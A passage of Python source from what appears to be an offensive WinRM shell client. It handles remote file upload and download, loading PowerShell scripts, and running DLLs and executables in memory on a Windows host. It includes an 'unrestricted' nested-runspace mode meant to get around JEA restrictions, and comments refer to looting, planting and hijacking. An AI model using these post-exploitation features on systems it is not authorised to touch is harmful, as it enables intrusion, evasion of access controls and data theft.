                    directory_prefix, partial_name = get_directory_and_partial_name(
                        current_arg_text_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".ps1"
                    )
                else:
                    # Still completing the 1st argument (local_path)
                    current_arg_text_being_completed = path_being_completed = args[0]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".ps1"
                    )
            else:
                # More than 1 argument, e.g., "loadps local_path extra_arg"
                pass
        elif actual_command_name in ["loaddll"]:
            # syntax: loaddll <local_path>
            num_args_present = len(args)

            if num_args_present == 0:
                # User typed "loaddll "
                # Completing the 1st argument (local_path), currently empty
                current_arg_text_being_completed = ""
                directory_prefix, partial_name = get_directory_and_partial_name(
                    current_arg_text_being_completed, sep=os.sep
                )
                suggestions = get_local_path_suggestions(
                    directory_prefix, partial_name, extension=".dll"
                )
            elif num_args_present == 1:
                # We have "loaddll arg1" or "loaddll local_path "
                if path_typed_segment.endswith(" "):
                    # 1st argument (local_path) is complete, currently empty.
                    current_arg_text_being_completed = ""
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        current_arg_text_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".dll"
                    )
                else:
                    # Still completing the 1st argument (local_path)
                    current_arg_text_being_completed = path_being_completed = args[0]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".dll"
                    )
            else:
                # More than 1 argument, e.g., "loaddll local_path extra_arg"
                pass
        elif actual_command_name in ["runexe"]:
            # syntax: runexe <local_path>
            num_args_present = len(args)

            if num_args_present == 0:
                # User typed "runexe "
                # Completing the 1st argument (local_path), currently empty
                current_arg_text_being_completed = ""
                directory_prefix, partial_name = get_directory_and_partial_name(
                    current_arg_text_being_completed, sep=os.sep
                )
                suggestions = get_local_path_suggestions(
                    directory_prefix, partial_name, extension=".exe"
                )
            elif num_args_present == 1:
                # We have "runexe arg1" or "runexe local_path "
                if path_typed_segment.endswith(" "):
                    # 1st argument (local_path) is complete, currently empty.
                    current_arg_text_being_completed = ""
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        current_arg_text_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".exe"
                    )
                else:
                    # Still completing the 1st argument (local_path)
                    current_arg_text_being_completed = path_being_completed = args[0]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name, extension=".exe"
                    )
            else:
                # More than 1 argument, e.g., "runexe local_path extra_arg"
                pass
        else:
            if actual_command_name == "cd":
                dirs_only = True

            current_arg_text_being_completed = path_being_completed = path_typed_segment

            if path_being_completed.startswith('"'):
                path_being_completed = current_arg_text_being_completed.strip('"')

            directory_prefix, partial_name = get_directory_and_partial_name(
                path_being_completed, sep="\\"
            )
            suggestions = get_remote_path_suggestions(
                self.r_pool, directory_prefix, partial_name, dirs_only
            )

        for sugg_path in suggestions:

            # If the path doesn't start with a drive letter, prepend the directory_prefix
            if (
                not re.match(r"^[a-zA-Z]:", directory_prefix)
                and directory_prefix
                and directory_prefix.endswith("\\")
            ):
                sugg_path = f"{directory_prefix}{sugg_path}"

            text_to_insert_in_prompt = sugg_path

            if " " in sugg_path:
                # If the path contains spaces, quote it
                text_to_insert_in_prompt = f'"{sugg_path}"'

            yield Completion(
                text_to_insert_in_prompt,
                start_position=-len(
                    current_arg_text_being_completed
                ),  # Use the length of quoted part
                display=sugg_path,
            )


def get_ps_script(script_name: str) -> str:
    """
    Returns the content of a PowerShell script from the package resources.
    """
    try:
        with resources.path("devil_winrm._ps", script_name) as script_path:
            return script_path.read_text()
    except FileNotFoundError:
        ui.err(f"Script {script_name} not found.")
        log.error(f"Script {script_name} not found.")
        return ""


def _try_json(line: str) -> typing.Optional[dict]:
    """
    Parses one JSON line from a helper script's output, returning None instead
    of raising if the line isn't JSON. This keeps the file-transfer/exec
    protocols robust when running through the unrestricted-runspace wrapper,
    where an occasional non-JSON line (e.g. a re-emitted error) may appear.
    """
    try:
        return json.loads(line)
    except (ValueError, TypeError):
        return None


def quoted_command_split(command: str) -> list[str]:
    """
    Splits a command string into tokens, respecting single- and double-quoted
    spans (so paths with spaces survive). The quote characters are kept in the
    returned tokens -- callers strip them with unquote()/.strip(...) and the
    completer inspects them -- so this stays a drop-in for the previous splitter,
    minus its two bugs: it used to ignore single quotes entirely and silently
    *drop* any token containing a mid-word double quote.
    """
    tokens: list[str] = []
    current: list[str] = []
    quote: typing.Optional[str] = None  # active quote char, or None
    in_token = False

    for ch in command:
        if quote is not None:
            current.append(ch)
            if ch == quote:
                quote = None
        elif ch in ('"', "'"):
            quote = ch
            current.append(ch)
            in_token = True
        elif ch.isspace():
            if in_token:
                tokens.append("".join(current))
                current = []
                in_token = False
        else:
            current.append(ch)
            in_token = True

    if in_token:
        tokens.append("".join(current))
    return tokens


def _has_wildcard(text: str) -> bool:
    """True if `text` uses a glob wildcard (* or ?) we should expand."""
    return "*" in text or "?" in text


def enumerate_local_files(
    local_arg: str,
) -> typing.Tuple[typing.Optional[list], bool, typing.Optional[Path]]:
    """
    Resolves a local upload argument into the concrete files to send.

    Returns (files, collection, base):
      - wildcard (``*.txt``): files in that directory matching it, one level
        deep; rel is the file name; collection=True.
      - directory: every file underneath it (recursively); rel is the path
        relative to the directory; collection=True.
      - single file: ``[(path, name)]``; collection=False.
      - nothing found / bad path: ``(None, False, None)``.

    `files` is a list of ``(absolute_local_path, rel_path)`` tuples.
    """
    if _has_wildcard(local_arg):
        parent = Path(os.path.dirname(local_arg) or ".").expanduser()
        pattern = os.path.basename(local_arg)
        if not parent.is_dir():
            return None, False, None
        matches = sorted(f for f in parent.glob(pattern) if f.is_file())
        return [(str(f.resolve()), f.name) for f in matches], True, parent

    p = Path(local_arg).expanduser()
    if p.is_dir():
        base = p.resolve()
        files = sorted(f for f in base.rglob("*") if f.is_file())
        # rel is relative to the directory's PARENT so the folder itself is
        # recreated on the far side (upload mydir dst -> dst\mydir\..., like
        # `cp -r`), instead of dumping its contents flat into the destination.
        return [(str(f), str(f.relative_to(base.parent))) for f in files], True, base
    if p.is_file():
        return [(str(p.resolve()), p.name)], False, p.parent
    return None, False, None


def remote_pwd(r_pool: RunspacePool, unrestricted: bool) -> typing.Optional[str]:
    """
    Current remote working directory, from whichever runspace transfers run in:
    the nested unrestricted one after `unrestrict`, else the outer pool. Used to
    resolve relative remote paths for upload/download the same way the prompt does.
    """
    if unrestricted:
        return get_unrestricted_location(r_pool)
    return get_single_property(r_pool, "Get-Location", {}, "Path")


def enumerate_remote_files(
    r_pool: RunspacePool, path: str, unrestricted: bool = False
) -> typing.Tuple[list, bool, list]:
    """
    Enumerates the remote files a download should fetch (single file, wildcard,
    or whole directory) via enumerate.ps1. Runs in the nested runspace when
    unrestricted so it sees the same cmdlets/filesystem as the transfer will.

    Returns (files, collection, errors):
      - files: list of ``(full_remote_path, rel_path)`` tuples,
      - collection: True for a wildcard/directory (local target is a folder),
      - errors: any non-fatal messages (unreadable entries, bad path).
    """
    script = get_ps_script("enumerate.ps1")
    ps = PowerShell(r_pool)
    if unrestricted:
        ps.add_script(
            build_unrestricted_wrapper(script, {"Path": path, "Recurse": True})
        )
    else:
        ps.add_script(script)
        ps.add_parameter("Path", path)
        ps.add_parameter("Recurse", True)
    try:
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return [], False, ["Remote enumeration failed on this endpoint."]

    files, collection, errors = _parse_remote_enumeration(ps.output)
    if ps.streams.error:
        for err in ps.streams.error:
            errors.append(str(err._to_string))
    return files, collection, errors


def _parse_remote_enumeration(output_lines: list) -> typing.Tuple[list, bool, list]:
    """Parses enumerate.ps1's JSON lines into (files, collection, errors)."""
    files: list = []
    collection = False
    errors: list = []
    for line in output_lines:
        obj = _try_json(line)
        if obj is None:
            continue
        kind = obj.get("Type")
        if kind == "Base":
            collection = bool(obj.get("Collection"))
        elif kind == "File":
            files.append((obj["Full"], obj["Rel"]))
        elif kind == "Error":
            errors.append(obj.get("Message", "Unknown error"))
    return files, collection, errors


def ensure_remote_dir(
    r_pool: RunspacePool, remote_dir: str, unrestricted: bool = False
) -> bool:
    """
    Creates `remote_dir` (and any missing parents) on the target, so uploading
    into a recreated folder tree doesn't fail when a subdirectory is missing.
    Uses raw .NET [IO.Directory]::CreateDirectory (idempotent). Runs in the
    nested runspace when unrestricted, matching where the file write happens.
    """
    if not remote_dir:
        return True
    inner = "param($D) [void][System.IO.Directory]::CreateDirectory($D)"
    ps = PowerShell(r_pool)
    if unrestricted:
        ps.add_script(build_unrestricted_wrapper(inner, {"D": remote_dir}))
    else:
        ps.add_script(inner)
        ps.add_parameter("D", remote_dir)
    try:
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return False
    return not ps.had_errors


def download_file(
    r_pool: RunspacePool, remote_path: str, local_path: str, unrestricted: bool = False
) -> bool:
    ps = PowerShell(r_pool)
    script = get_ps_script("fetch.ps1")
    # When unrestricted, run the fetch script in the nested runspace. Note it
    # then streams non-incrementally (all chunks arrive when the nested
    # pipeline finishes), so the progress bar fills at the end.
    if unrestricted:
        ps.add_script(build_unrestricted_wrapper(script, {"FilePath": remote_path}))
    else:
        ps.add_script(script)
        ps.add_parameter("FilePath", remote_path)
    ps.begin_invoke()

    ts = int(time.time())
    tmp_file_path = Path(tempfile.gettempdir()) / f"devil-winrm.file_{ts}.tmp"
    desc = os.path.basename(remote_path.replace("\\", "/")) or remote_path

    metadata = {}
    remote_error = False
    progress = ui.make_transfer_progress()
    task = None
    try:
        # Create a temporary file to store the downloaded data
        with progress, open(tmp_file_path, "ab+") as bin:
            cursor = 0
            while ps.state == PSInvocationState.RUNNING and not remote_error:
                with DelayedKeyboardInterrupt():
                    ps.poll_invoke()
                output = ps.output
                for line in output[cursor:]:
                    line = _try_json(line)
                    if line is None:
                        continue
                    if line["Type"] == "Error":
                        ui.err(f"Error: {line['Message']}")
                        log.error(f"Error: {line['Message']}")
                        remote_error = True
                        break
                    elif line["Type"] == "Metadata":
                        metadata = line
                        if task is None:
                            task = progress.add_task(
                                f"Downloading {desc}",
                                total=metadata.get("FileSize", 0),
                            )
                    elif line["Type"] == "Chunk":
                        if task is None:
                            # Chunk before metadata (shouldn't happen): fall back
                            # to an indeterminate bar rather than crash.
                            task = progress.add_task(
                                f"Downloading {desc}", total=None
                            )
                        chunk = base64.b64decode(line["Base64Data"])
                        bin.write(chunk)
                        # Advance by the real decoded length -- exact, unlike
                        # updating by a fixed ChunkSize which over-counts the
                        # last partial chunk.
                        progress.update(task, advance=len(chunk))
                cursor = len(output)

        # Clean up the temp file on a remote error (done after the `with` closes
        # it -- Windows won't unlink a file that's still open).
        if remote_error:
            Path(tmp_file_path).unlink(missing_ok=True)
            return False

        if ps.had_errors and ps.streams.error:
            for error in ps.streams.error:
                ui.err(str(error))

    except KeyboardInterrupt:
        Path(tmp_file_path).unlink(missing_ok=True)
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()
        # Re-raise so a batch (wildcard/directory) download aborts cleanly
        # instead of silently continuing to the next file.
        raise

    # The transfer can finish without ever yielding metadata (e.g. a restricted
    # endpoint rejected fetch.ps1): treat that as a clean failure rather than
    # KeyError-ing on metadata["FileHash"].
    if "FileHash" not in metadata:
        ui.err("Download failed: the remote host returned no file metadata.")
        log.error("Download failed: no metadata returned.")
        Path(tmp_file_path).unlink(missing_ok=True)
        return False

    # Verify the downloaded file's hash (streamed -- large files never buffered whole)
    hexdigest = md5_file(tmp_file_path)
    if metadata["FileHash"].lower() == hexdigest:
        # If the hash matches, rename the temporary file to the final name
        try:
            shutil.move(str(tmp_file_path), local_path)
        except Exception as e:
            ui.err(f"Error saving file: {e}")
            log.error(f"Error saving file: {e}")
            Path(tmp_file_path).unlink(missing_ok=True)
            return False
        ui.ok(f"File downloaded successfully and saved as: {local_path}")
        log.info("File downloaded successfully and saved as: {}".format(local_path))
        return True
    else:
        ui.err("File hash mismatch. Downloaded file may be corrupted. Left at: "
               "{}".format(tmp_file_path))
        log.error("File hash mismatch. Downloaded file may be corrupted. Left at: "
                  "{}".format(tmp_file_path))
        return False


def upload_file(
    r_pool: RunspacePool, local_path: str, remote_path: str, unrestricted: bool = False
) -> bool:
    hexdigest = md5_file(local_path).upper()  # streamed -- see md5_file()
    file_size = Path(local_path).stat().st_size
    chunk_size_bytes = 65536  # 64 KB
    # A 0-byte file still needs exactly one "create + finalize" chunk (type 3)
    # so the remote side creates the (empty) file and reports its hash;
    # otherwise the loop wouldn't run and we'd falsely report a hash mismatch.
    total_chunks = max(1, (file_size + chunk_size_bytes - 1) // chunk_size_bytes)
    metadata = {"FileHash": ""}  # pseudo metadata until the remote confirms

    ps = None
    progress = ui.make_transfer_progress()
    with open(local_path, "rb") as bin, progress:
        task = progress.add_task(
            f"Uploading {os.path.basename(local_path)}", total=file_size
        )
        try:
            temp_file_path = ""
            for i in range(total_chunks):
                start_offset = i * chunk_size_bytes
                bin.seek(start_offset)
                chunk = bin.read(chunk_size_bytes)

                # Chunk type tells send.ps1 what to do:
                #   0 create temp file (more chunks follow)
                #   1 last chunk -> finalize + hash-verify + move
                #   2 intermediate chunk -> append
                #   3 only chunk (small/empty file) -> create + finalize at once
                if i == 0 and total_chunks == 1:
                    chunk_type = 3
                elif i == 0:
                    chunk_type = 0
                elif i == total_chunks - 1:
                    chunk_type = 1
                else:
                    chunk_type = 2

                base64_chunk = base64.b64encode(chunk).decode("utf-8")

                # Collect this chunk's parameters, then bind them either
                # directly (normal) or via the nested-runspace wrapper
                # (unrestricted) so upload works even when a JEA role hides the
                # file cmdlets send.ps1 relies on.
                params = {
                    "Base64Chunk": base64_chunk,
                    "ChunkType": chunk_type,
                }
                if chunk_type == 1:
                    # If it's the last chunk, we provide the file path and hash
                    params["TempFilePath"] = temp_file_path
                    params["FilePath"] = remote_path
                    params["FileHash"] = hexdigest
                elif chunk_type == 2:
                    params["TempFilePath"] = temp_file_path
                elif chunk_type == 3:
                    params["FilePath"] = remote_path
                    params["FileHash"] = hexdigest

                script = get_ps_script("send.ps1")
                with DelayedKeyboardInterrupt():
                    ps = PowerShell(r_pool)
                    if unrestricted:
                        ps.add_script(build_unrestricted_wrapper(script, params))
                    else:
                        ps.add_script(script)
                        for name, value in params.items():
                            ps.add_parameter(name, value)

                    ps.begin_invoke()

                    while ps.state == PSInvocationState.RUNNING:
                        ps.poll_invoke()
                output = ps.output

                for line in output:
                    line = _try_json(line)
                    if line is None:
                        continue
                    if line["Type"] == "Metadata":
                        metadata = line
                        if "TempFilePath" in metadata:
                            temp_file_path = metadata["TempFilePath"]

                    if line["Type"] == "Error":
                        ui.err(f"Error: {line['Message']}")
                        log.error(f"Error: {line['Message']}")
                        return False
                if ps.had_errors and ps.streams.error:
                    for error in ps.streams.error:
                        ui.err(str(error))
                # Real decoded length -- exact for every chunk type (a single
                # chunk holds the whole small/empty file).
                progress.update(task, advance=len(chunk))

            # Verify the hash the remote host reported after finalizing
            if metadata.get("FileHash") == hexdigest:
                ui.ok(f"File uploaded successfully as: {metadata['FilePath']}")
                log.info(
                    "File uploaded successfully as: {}".format(metadata["FilePath"])
                )
                return True
            else:
                ui.err("File hash mismatch. Uploaded file may be corrupted.")
                log.error("File hash mismatch. Uploaded file may be corrupted.")
                return False

        except KeyboardInterrupt:
            if ps is not None and ps.state == PSInvocationState.RUNNING:
                log.info("Stopping command execution.")
                ps.stop()
            # Re-raise so a batch (wildcard/directory) upload aborts cleanly.
            raise


def _rel_parts(rel: str) -> list:
    """Splits a relative path (either separator) into its non-empty components."""
    return [p for p in rel.replace("\\", "/").split("/") if p]


def _remote_parent(remote_path: str) -> str:
    """Parent directory of a Windows remote path, keeping a drive root's slash."""
    rp = remote_path.rstrip("\\")
    idx = rp.rfind("\\")
    if idx == -1:
        return ""
    parent = rp[:idx]
    if len(parent) == 2 and parent[1] == ":":  # "C:" -> "C:\" (drive root)
        parent += "\\"
    return parent


def _report_batch(verb: str, ok: int, failed: int, total: int) -> None:
    msg = f"{verb} {ok}/{total} file(s)"
    if failed:
        ui.warn(msg + f"; {failed} failed.")
    else:
        ui.ok(msg + ".")


def _resolve_remote_dir(
    r_pool: RunspacePool, remote_arg: str, unrestricted: bool
) -> typing.Optional[str]:
    """Resolves a remote *directory* argument to an absolute path (for batch upload)."""
    remote_arg = remote_arg.strip().rstrip("\\/")
    if remote_arg in ("", "."):
        return remote_pwd(r_pool, unrestricted)
    if re.match(r"^[a-zA-Z]:", remote_arg):
        return remote_arg
    pwd = remote_pwd(r_pool, unrestricted)
    if not pwd:
        return None
    return f"{pwd.rstrip(chr(92))}\\{remote_arg}"


def _resolve_remote_upload_path(
    r_pool: RunspacePool, remote_arg: str, file_name: str, unrestricted: bool
) -> typing.Optional[str]:
    """Resolves the remote target for a single-file upload (dir / '.' / trailing '\\')."""
    remote_path = remote_arg
    if not re.match(r"^[a-zA-Z]:", remote_path):
        pwd = remote_pwd(r_pool, unrestricted)
        if not pwd:
            ui.err("Could not resolve the remote current directory.")
            return None
        if remote_path in (".", ""):
            remote_path = f"{pwd}\\{file_name}"
        else:
            remote_path = f"{pwd}\\{remote_path}"
    if remote_path.endswith("\\"):
        remote_path = f"{remote_path}{file_name}"
    return remote_path


def download_command(
    r_pool: RunspacePool, remote_arg: str, local_arg: str, unrestricted: bool = False
) -> None:
    """
    Handles `download`: a single file, a wildcard (e.g. C:\\loot\\*.jpg), or a
    whole directory (recursively). Files are fetched one by one; a failure on
    one (denied, missing, hash mismatch) is reported and the batch continues.
    """
    files, collection, errors = enumerate_remote_files(r_pool, remote_arg, unrestricted)
    for msg in errors:
        ui.warn(msg)
    if not files:
        if not errors:
            ui.err(f"No remote files matched '{remote_arg}'.")
        return

    # Single file (not a wildcard/dir): keep the familiar local-path semantics --
    # the target may be an existing directory (keep name) or an explicit file.
    if not collection and len(files) == 1:
        remote_file, _rel = files[0]
        file_name = remote_file.replace("/", "\\").split("\\")[-1]
        lp = Path(local_arg).expanduser()
        if lp.is_dir() or local_arg.endswith((os.sep, "/")):
            local_target = lp.resolve().joinpath(file_name)
        else:
            local_target = lp.resolve()
        local_target.parent.mkdir(parents=True, exist_ok=True)
        download_file(r_pool, remote_file, str(local_target), unrestricted)
        return

    # Wildcard / directory: local_arg is the destination folder; recreate the tree.
    local_base = Path(local_arg).expanduser().resolve()
    ui.info(f"Downloading {len(files)} file(s) to {local_base} ...")
    ok = failed = 0
    try:
        for remote_file, rel in files:
            local_target = local_base.joinpath(*_rel_parts(rel))
            local_target.parent.mkdir(parents=True, exist_ok=True)
            if download_file(r_pool, remote_file, str(local_target), unrestricted):
                ok += 1
            else:
                failed += 1
    except KeyboardInterrupt:
        ui.warn("Batch download interrupted; stopping.")
    _report_batch("Downloaded", ok, failed, len(files))


def upload_command(
    r_pool: RunspacePool, local_arg: str, remote_arg: str, unrestricted: bool = False
) -> None:
    """
    Handles `upload`: a single file, a wildcard (e.g. ./*.txt), or a whole
    directory (recursively, recreating its tree remotely). Files are sent one by
    one; a failure on one is reported and the batch continues.
    """
    files, collection, _base = enumerate_local_files(local_arg)
    if files is None:
        ui.err(f"Local path '{local_arg}' does not exist.")
        return
    if not files:
        ui.err(f"No local files matched '{local_arg}'.")
        return

    # Single file: keep the familiar remote-path semantics (dir / '.' / trailing).
    if not collection and len(files) == 1:
        local_file, file_name = files[0]
        remote_target = _resolve_remote_upload_path(
            r_pool, remote_arg, file_name, unrestricted
        )
        if remote_target is None:
            return
        ensure_remote_dir(r_pool, _remote_parent(remote_target), unrestricted)
        upload_file(r_pool, local_file, remote_target, unrestricted)
        return

    # Wildcard / directory: remote_arg is the destination folder.
    remote_base = _resolve_remote_dir(r_pool, remote_arg, unrestricted)
    if not remote_base:
        ui.err("Could not resolve the remote destination directory.")
        return
    remote_base = remote_base.rstrip("\\")

    # Pre-create every remote directory we'll write into (once each).
    targets = []
    dirs = set()
    for local_file, rel in files:
        remote_target = remote_base + "\\" + rel.replace("/", "\\")
        targets.append((local_file, remote_target))
        dirs.add(_remote_parent(remote_target))
    for d in sorted(dirs):
        ensure_remote_dir(r_pool, d, unrestricted)

    ui.info(f"Uploading {len(targets)} file(s) to {remote_base} ...")
    ok = failed = 0
    try:
        for local_file, remote_target in targets:
            if upload_file(r_pool, local_file, remote_target, unrestricted):
                ok += 1
            else:
                failed += 1
    except KeyboardInterrupt:
        ui.warn("Batch upload interrupted; stopping.")
    _report_batch("Uploaded", ok, failed, len(targets))


def _read_text_auto_encoding(path) -> str:
    """
    Reads file with enc utf-8-sig, utf-8, utf-16, and latin-1.
    Tries multiple encodings to read the file and returns the content as a string.
    Raises UnicodeDecodeError/Exception if all encodings fail.
    """
    text_file_encodings = ["utf-8-sig", "utf-8", "utf-16", "latin-1"]
    for enc in text_file_encodings:
        try:
            with open(path, "r", encoding=enc) as f:
                text = f.read()
            log.debug(f"Read '{path}' using encoding {enc}")
            return text
        except UnicodeDecodeError:
            continue
        except Exception:
            raise
    # UnicodeDecodeError's constructor needs 5 args, so raising it with a bare
    # message would itself throw TypeError; use a plain error instead. (In
    # practice latin-1 decodes any byte sequence, so this is defensive.)
    raise RuntimeError("All preferred encodings failed for file: {}".format(path))


def load_ps(r_pool: RunspacePool, local_path: str, unrestricted: bool = False):
    ps = PowerShell(r_pool)
    try:
        try:
            script = _read_text_auto_encoding(local_path)
        except Exception as e:
            ui.err(f"Error reading ps script file: {e}")
            log.error(f"Error reading ps script file: {e}")
            return
        # Remove block comments (<#...#>) to avoid matching commented-out functions
        content = re.sub(r"<#.*?#>", "", script, flags=re.DOTALL)
        # Find all function names in the script
        pattern = r"function\s+([a-zA-Z0-9_-]+)\s*(?={|$)"
        function_names = re.findall(pattern, content, re.MULTILINE | re.IGNORECASE)

        inner = f". {{ {script} }}"  # Dot sourcing the script
        # When unrestricted, dot-source into the nested runspace so the loaded
        # functions live in the same context as subsequently typed commands.
        if unrestricted:
            ps.add_script(build_unrestricted_wrapper(inner))
        else:
            ps.add_script(inner)
        ps.begin_invoke()

        while ps.state == PSInvocationState.RUNNING:
            with DelayedKeyboardInterrupt():
                ps.poll_invoke()

        if ps.streams.error:
            ui.err("Failed to load PowerShell script.")
            log.error(f"Failed to load PowerShell script '{local_path}'.")
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
                log.error("\tCategoryInfo: {}".format(error.message))
                log.error("\tFullyQualifiedErrorId: {}".format(error.fq_error))
        else:
            ui.ok("PowerShell script loaded successfully.")
            log.info(f"PowerShell script '{local_path}' loaded successfully.")
            global COMMAND_SUGGESTIONS
            # Update the command suggestions with the function names
            new_suggestions = []
            for func in function_names:
                if func not in COMMAND_SUGGESTIONS:
                    new_suggestions += [func]
            if new_suggestions:
                COMMAND_SUGGESTIONS += new_suggestions
                print(
                    CYAN
                    + "[*] New commands available (use TAB to autocomplete):"
                    + RESET
                )
                print(", ".join(new_suggestions))
    except KeyboardInterrupt:
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def run_ps(r_pool: RunspacePool, local_path: str, unrestricted: bool = False) -> None:
    """Runs a local PowerShell script on the remote host."""
    ps = PowerShell(r_pool)
    try:
        try:
            script = _read_text_auto_encoding(local_path)
        except Exception as e:
            ui.err(f"Error reading ps script file: {e}")
            log.error(f"Error reading ps script file: {e}")
            return

        if unrestricted:
            # Run the script in the nested runspace piped through Out-String
            # -Stream -- the same robust rendering every other unrestricted
            # command now uses (no CLIXML round-trip to mangle string output).
            width = max(80, shutil.get_terminal_size((120, 30)).columns)
            ps.add_script(build_unrestricted_wrapper_outstring(script, width))
            ps.begin_invoke()
            cursor = 0
            while ps.state == PSInvocationState.RUNNING:
                with DelayedKeyboardInterrupt():
                    ps.poll_invoke()
                for line in ps.output[cursor:]:
                    _emit_line(line)
                cursor = len(ps.output)
            for line in ps.output[cursor:]:
                _emit_line(line)
        else:
            ps.add_script(script)
            ps.begin_invoke()
            cursor = 0
            while ps.state == PSInvocationState.RUNNING:
                with DelayedKeyboardInterrupt():
                    ps.poll_invoke()
                output = ps.output
                for line in output[cursor:]:
                    print(line)
                cursor = len(output)

        if ps.streams.error:
            ui.err("Failed to run PowerShell script.")
            log.error(f"Failed to run PowerShell script '{local_path}'.")
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
                log.error("\tCategoryInfo: {}".format(error.message))
                log.error("\tFullyQualifiedErrorId: {}".format(error.fq_error))
        else:
            ui.ok("PowerShell script ran successfully.")
            log.info(f"PowerShell script '{local_path}' ran successfully.")
    except KeyboardInterrupt:
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def load_dll(r_pool: RunspacePool, local_path: str, unrestricted: bool = False) -> None:
    """Uploads in-memory and loads a local DLL on the remote host, then invokes a specified function."""
    ps = PowerShell(r_pool)
    try:
        with open(local_path, "rb") as dll_file:
            dll_data = dll_file.read()
            base64_dll = base64.b64encode(dll_data).decode("utf-8")

        script = get_ps_script("loaddll.ps1")
        if unrestricted:
            ps.add_script(
                build_unrestricted_wrapper(script, {"Base64Dll": base64_dll})
            )
        else:
            ps.add_script(script)
            ps.add_parameter("Base64Dll", base64_dll)
        ps.begin_invoke()

        cursor = 0
        name = ""
        while ps.state == PSInvocationState.RUNNING:
            with DelayedKeyboardInterrupt():
                ps.poll_invoke()
            output = ps.output
            for line in output[cursor:]:
                line = _try_json(line)
                if line is None:
                    continue
                if line["Type"] == "Error":
                    ui.err(f"Error: {line['Message']}")
                    log.error(f"Error: {line['Message']}")
                    return
                elif line["Type"] == "Metadata":
                    if "Name" in line:
                        name = line["Name"]
                        ui.ok(f"Loading '{name}' as a module...")
                        log.info(f"Loading '{name}' as a module...")
                    elif "Funcs" in line:
                        print(
                            CYAN
                            + "[*] New commands available (use TAB to autocomplete):"
                            + RESET
                        )
                        print(", ".join(line["Funcs"]))
                        global COMMAND_SUGGESTIONS
                        new_suggestions = []
                        for func in line["Funcs"]:
                            if func not in COMMAND_SUGGESTIONS:
                                new_suggestions += [func]
                        if new_suggestions:
                            COMMAND_SUGGESTIONS += new_suggestions
            cursor = len(output)

        if ps.streams.error:
            ui.err("Failed to load DLL")
            log.error(f"Failed to load DLL '{local_path}'")
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
                log.error("\tCategoryInfo: {}".format(error.message))
                log.error("\tFullyQualifiedErrorId: {}".format(error.fq_error))
        else:
            ui.ok(f"DLL '{name}' loaded successfully.")
            log.info(f"DLL '{local_path}' loaded successfully.")
    except KeyboardInterrupt:
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def run_exe(
    r_pool: RunspacePool, local_path: str, args: str = "", unrestricted: bool = False
) -> None:
    """Uploads in-memory and runs a local executable on the remote host."""
    ps = PowerShell(r_pool)
    file_path = Path(local_path)
    file_size = file_path.stat().st_size
    print(
        BLUE + f"[*] Uploading in-memory ({file_size} bytes) and executing..." + RESET
    )
    log.info(f"Uploading in-memory {file_size} bytes and executing...")
    try:
        with open(local_path, "rb") as exe_file:
            exe_data = exe_file.read()
            base64_exe = base64.b64encode(exe_data).decode("utf-8")

        # str.split() (no sep) yields [] for an empty/blank string -- so a
        # parameterless EXE gets no phantom "" argument -- and collapses runs
        # of whitespace between real args.
        exe_args = args.split()
        script = get_ps_script("exec.ps1")
        if unrestricted:
            ps.add_script(
                build_unrestricted_wrapper(
                    script,
                    {"Base64Exe": base64_exe, "ExeArgs": exe_args},
                    emit_errors=True,
                )
            )
        else:
            ps.add_script(script)
            ps.add_parameter("Base64Exe", base64_exe)
            ps.add_parameter("ExeArgs", exe_args)
        ps.begin_invoke()

        cursor = 0
        while ps.state == PSInvocationState.RUNNING:
            with DelayedKeyboardInterrupt():
                ps.poll_invoke()
            output = ps.output
            for line in output[cursor:]:
                print(line)
            cursor = len(output)

        if ps.streams.error:
            ui.err("Failed to run executable.")
            log.error(f"Failed to run executable '{local_path}'.")
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
                log.error("\tCategoryInfo: {}".format(error.message))
                log.error("\tFullyQualifiedErrorId: {}".format(error.fq_error))
        else:
            ui.ok("Executable ran successfully.")
            log.info(f"Executable '{local_path}' ran successfully.")
    except KeyboardInterrupt:
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def _run_structured_command(r_pool: RunspacePool, command: str) -> None:
    """
    Run a single cmdlet call in a **NoLanguage** JEA session, where add_script is
    rejected outright ("The syntax is not supported by this runspace ... no-language
    mode"). Parses `<Cmdlet> -Param val -Switch positional` and invokes it via the
    structured add_cmdlet API -- the only thing NoLanguage allows -- so the operator
    can actually run the manual vectors jea-audit points at (Copy-Item plant/hijack/
    loot, the -WhatIf .psrc search, ...). Host writes (Write-Host / -WhatIf) are
    surfaced too, via the pool's capturing host.
    """
    parsed = _parse_structured_command(command)
    if parsed is None:
        ui.err("NoLanguage: only ONE structured cmdlet call can run here -- no pipelines, "
